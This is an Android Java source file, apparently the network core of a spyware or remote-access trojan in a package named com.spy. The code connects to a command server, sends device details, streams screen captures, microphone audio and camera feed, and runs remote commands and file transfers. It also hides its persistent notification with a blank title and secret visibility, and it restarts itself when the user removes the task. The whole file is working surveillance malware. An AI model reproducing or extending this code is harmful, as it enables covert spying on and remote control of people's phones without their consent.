package com.spy;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;

import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.security.SecureRandom;
import java.util.ArrayDeque;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public final class Net {

    public static final byte CMD = 1, RESP = 2, STREAM = 3, PING = 4, PONG = 5,
            FILE = 6, HELLO = 7, AUDIO = 8, CAM = 9;

    private static final String CHAN = "spy";
    private static final int NOTE_ID = 77;

    private static final Object LOCK = new Object();
    private static final Object WQ = new Object();
    private static final ArrayDeque<byte[]> PRIO = new ArrayDeque<>();
    private static final ArrayDeque<byte[]> BULK = new ArrayDeque<>();
    private static final SecureRandom RNG = new SecureRandom();
    private static final SecretKeySpec KEY =
            new SecretKeySpec(Base64.decode(Config.KEY, Base64.NO_WRAP), "AES");
    private static final ExecutorService WORK = Executors.newFixedThreadPool(3);

    private static volatile Socket socket;
    private static volatile DataOutputStream out;
    private static volatile boolean live;
    private static volatile Svc svc;
    private static int attempt;
    private static long lastPong;
    private static Context ctx;
    private static volatile boolean quiet;

    private Net() {}

    public static void boot(Context c) {
        ctx = c.getApplicationContext();
        startService();
    }

    public static void startService() {
        Context c = ctx;
        if (c == null) return;
        Intent i = new Intent(c, Svc.class);
        try {
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i);
            else c.startService(i);
        } catch (Exception ignored) {}
    }

    public static void refresh() {
        Svc s = svc;
        if (s != null) s.retitle();
    }

    public static void promoteProjection() { refresh(); if (svc == null) startService(); }
    public static void promoteMic()        { refresh(); if (svc == null) startService(); }
    public static void promoteCam()        { refresh(); if (svc == null) startService(); }

    public static boolean live() { return live; }

    private static byte[] seal(byte[] plain) throws Exception {
        byte[] iv = new byte[12];
        RNG.nextBytes(iv);
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.ENCRYPT_MODE, KEY, new GCMParameterSpec(128, iv));
        byte[] ct = c.doFinal(plain);
        byte[] framed = new byte[12 + ct.length];
        System.arraycopy(iv, 0, framed, 0, 12);
        System.arraycopy(ct, 0, framed, 12, ct.length);
        return framed;
    }

    private static byte[] open(byte[] framed) throws Exception {
        Cipher c = Cipher.getInstance("AES/GCM/NoPadding");
        c.init(Cipher.DECRYPT_MODE, KEY, new GCMParameterSpec(128, framed, 0, 12));
        return c.doFinal(framed, 12, framed.length - 12);
    }

    private static byte[] plain(byte type, int chan, byte[] payload) {
        byte[] p = new byte[3 + payload.length];
        p[0] = type;
        p[1] = (byte) (chan >> 8);
        p[2] = (byte) chan;
        System.arraycopy(payload, 0, p, 3, payload.length);
        return p;
    }

    public static void send(byte type, int chan, byte[] payload) {
        try {
            byte[] sealed = seal(plain(type, chan, payload));
            synchronized (LOCK) {
                if (out == null) return;
                out.writeInt(sealed.length);
                out.write(sealed);
                out.flush();
            }
        } catch (Exception e) {
            drop();
        }
    }

    public static void sendText(int chan, String text) {
        send(RESP, chan, text.getBytes());
    }

    /** screen frames — bulk, droppable. */
    public static void stream(byte[] jpeg) {
        if (!live) return;
        synchronized (WQ) {
            if (BULK.size() > 24) BULK.pollFirst();
            BULK.addLast(jpeg);
        }
    }

    /** audio / camera — priority, never dropped unless truly saturated. */
    public static void fast(byte type, byte[] body) {
        if (!live) return;
        synchronized (WQ) {
            if (PRIO.size() > 120) PRIO.pollFirst();
            PRIO.addLast(plain(type, 0, body));
        }
    }

    private static void drop() {
        live = false;
        synchronized (LOCK) {
            try { if (socket != null) socket.close(); } catch (Exception ignored) {}
            socket = null;
            out = null;
        }
        synchronized (WQ) { PRIO.clear(); BULK.clear(); }
    }

    private static void loop() {
        while (true) {
            try {
                Socket s = new Socket();
                s.connect(new InetSocketAddress(Config.HOST, Config.PORT), 8000);
                s.setTcpNoDelay(true);
                s.setKeepAlive(true);
                s.setSendBufferSize(1 << 18);
                synchronized (LOCK) {
                    socket = s;
                    out = new DataOutputStream(s.getOutputStream());
                }
                live = true;
                attempt = 0;
                lastPong = System.currentTimeMillis();
                send(HELLO, 0, (Build.MANUFACTURER + " " + Build.MODEL).getBytes("UTF-8"));
                Outbox.flush(Net::send);
                pump(s);
                heartbeat();
                reader(s);
            } catch (Exception ignored) {
            } finally {
                drop();
            }
            sleep(nextDelay());
        }
    }

    private static long nextDelay() {
        long base = Math.min(Config.RECONNECT_MAX_MS, 2500L * (1L << Math.min(attempt++, 7)));
        long jitter = (long) (base * 0.25 * (RNG.nextDouble() * 2 - 1));
        return Math.max(1500L, base + jitter);
    }

    private static void sleep(long ms) {
        try { Thread.sleep(ms); } catch (InterruptedException ignored) {}
    }

    private static void pump(final Socket s) {
        Thread t = new Thread(() -> {
            while (live && socket == s) {
                byte[] p = null, b = null;
                synchronized (WQ) {
                    p = PRIO.pollFirst();
                    if (p == null) b = BULK.pollFirst();
                }
                if (p != null) { sendRaw(p); continue; }
                if (b != null) { send(STREAM, 0, b); continue; }
                sleep(3);
            }
        }, "spy-pump");
        t.setDaemon(true);
        t.start();
    }

    private static void sendRaw(byte[] plainFrame) {
        try {
            byte[] sealed = seal(plainFrame);
            synchronized (LOCK) {
                if (out == null) return;
                out.writeInt(sealed.length);
                out.write(sealed);
                out.flush();
            }
        } catch (Exception e) {
            drop();
        }
    }

    private static void heartbeat() {
        Thread t = new Thread(() -> {
            while (live) {
                send(PING, 0, new byte[0]);
                sleep(Config.HEARTBEAT_MS);
            }
        }, "spy-ping");
        t.setDaemon(true);
        t.start();
    }

    private static void reader(Socket s) throws Exception {
        DataInputStream in = new DataInputStream(s.getInputStream());
        while (live) {
            int len = in.readInt();
            if (len <= 0 || len > 8 << 20) throw new Exception("bad frame");
            byte[] buf = new byte[len];
            in.readFully(buf);
            byte[] p = open(buf);
            byte type = p[0];
            int chan = ((p[1] & 0xff) << 8) | (p[2] & 0xff);
            byte[] body = new byte[p.length - 3];
            System.arraycopy(p, 3, body, 0, body.length);

            if (type == PING) send(PONG, 0, new byte[0]);
            else if (type == PONG) lastPong = System.currentTimeMillis();
            else if (type == CMD) {
                final String cmd = new String(body);
                WORK.execute(() -> Ops.run(chan, cmd, Net::send));
            } else if (type == FILE) Ops.chunk(chan, body);

            if (System.currentTimeMillis() - lastPong > Config.STALE_MS) throw new Exception("stale");
        }
    }

    public static class Svc extends Service {

        private int mask = 0;

        @Override public IBinder onBind(Intent i) { return null; }

        @Override public void onCreate() {
            super.onCreate();
            svc = this;
            quiet = Config.QUIET;
        }

        @Override public void onDestroy() {
            if (svc == this) svc = null;
            super.onDestroy();
        }

        @Override public int onStartCommand(Intent i, int f, int id) {
            retitle();
            if (!live) {
                Thread t = new Thread(Net::loop, "spy-net");
                t.setDaemon(true);
                t.start();
            }
            Revive.arm(this);
            Harvest.arm(this);
            return START_STICKY;
        }

        /** union mask from real state — one id, one row, updated in place. */
        void retitle() {
            int t = 0;
            if (Build.VERSION.SDK_INT >= 29) {
                t |= ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
                if (Screen.running()) t |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION;
                if (Build.VERSION.SDK_INT >= 30) {
                    if (Cam.on()) t |= ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA;
                    if (Mic.on()) t |= ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE;
                }
            }
            mask = t;
            foreground();
        }

        private Notification note() {
            if (Build.VERSION.SDK_INT < 26) return null;
            NotificationManager nm = getSystemService(NotificationManager.class);
            NotificationChannel ch = nm.getNotificationChannel(CHAN);
            if (ch == null) {
                ch = new NotificationChannel(CHAN, " ",
                        quiet ? NotificationManager.IMPORTANCE_MIN
                              : NotificationManager.IMPORTANCE_LOW);
                ch.setShowBadge(false);
                ch.setSound(null, null);
                ch.enableVibration(false);
                ch.setLockscreenVisibility(Notification.VISIBILITY_SECRET);
                nm.createNotificationChannel(ch);
            }
            Notification.Builder b = new Notification.Builder(this, CHAN)
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setContentTitle("")
                    .setContentText("")
                    .setShowWhen(false)
                    .setOngoing(true)
                    .setOnlyAlertOnce(true)
                    .setLocalOnly(true)
                    .setVisibility(Notification.VISIBILITY_SECRET)
                    .setGroup("spy");
            b.setGroupAlertBehavior(Notification.GROUP_ALERT_SUMMARY);
            if (Build.VERSION.SDK_INT >= 31) {
                b.setForegroundServiceBehavior(Notification.FOREGROUND_SERVICE_IMMEDIATE);
            }
            return b.build();
        }

        private void foreground() {
            if (Build.VERSION.SDK_INT < 26) return;
            Notification n = note();
            try {
                if (mask != 0 && Build.VERSION.SDK_INT >= 29) {
                    startForeground(NOTE_ID, n, mask);
                } else {
                    startForeground(NOTE_ID, n);
                }
            } catch (Exception e) {
                try { startForeground(NOTE_ID, n); } catch (Exception ignored) {}
            }
        }

        @Override public void onTaskRemoved(Intent root) {
            Net.startService();
            super.onTaskRemoved(root);
        }
    }
}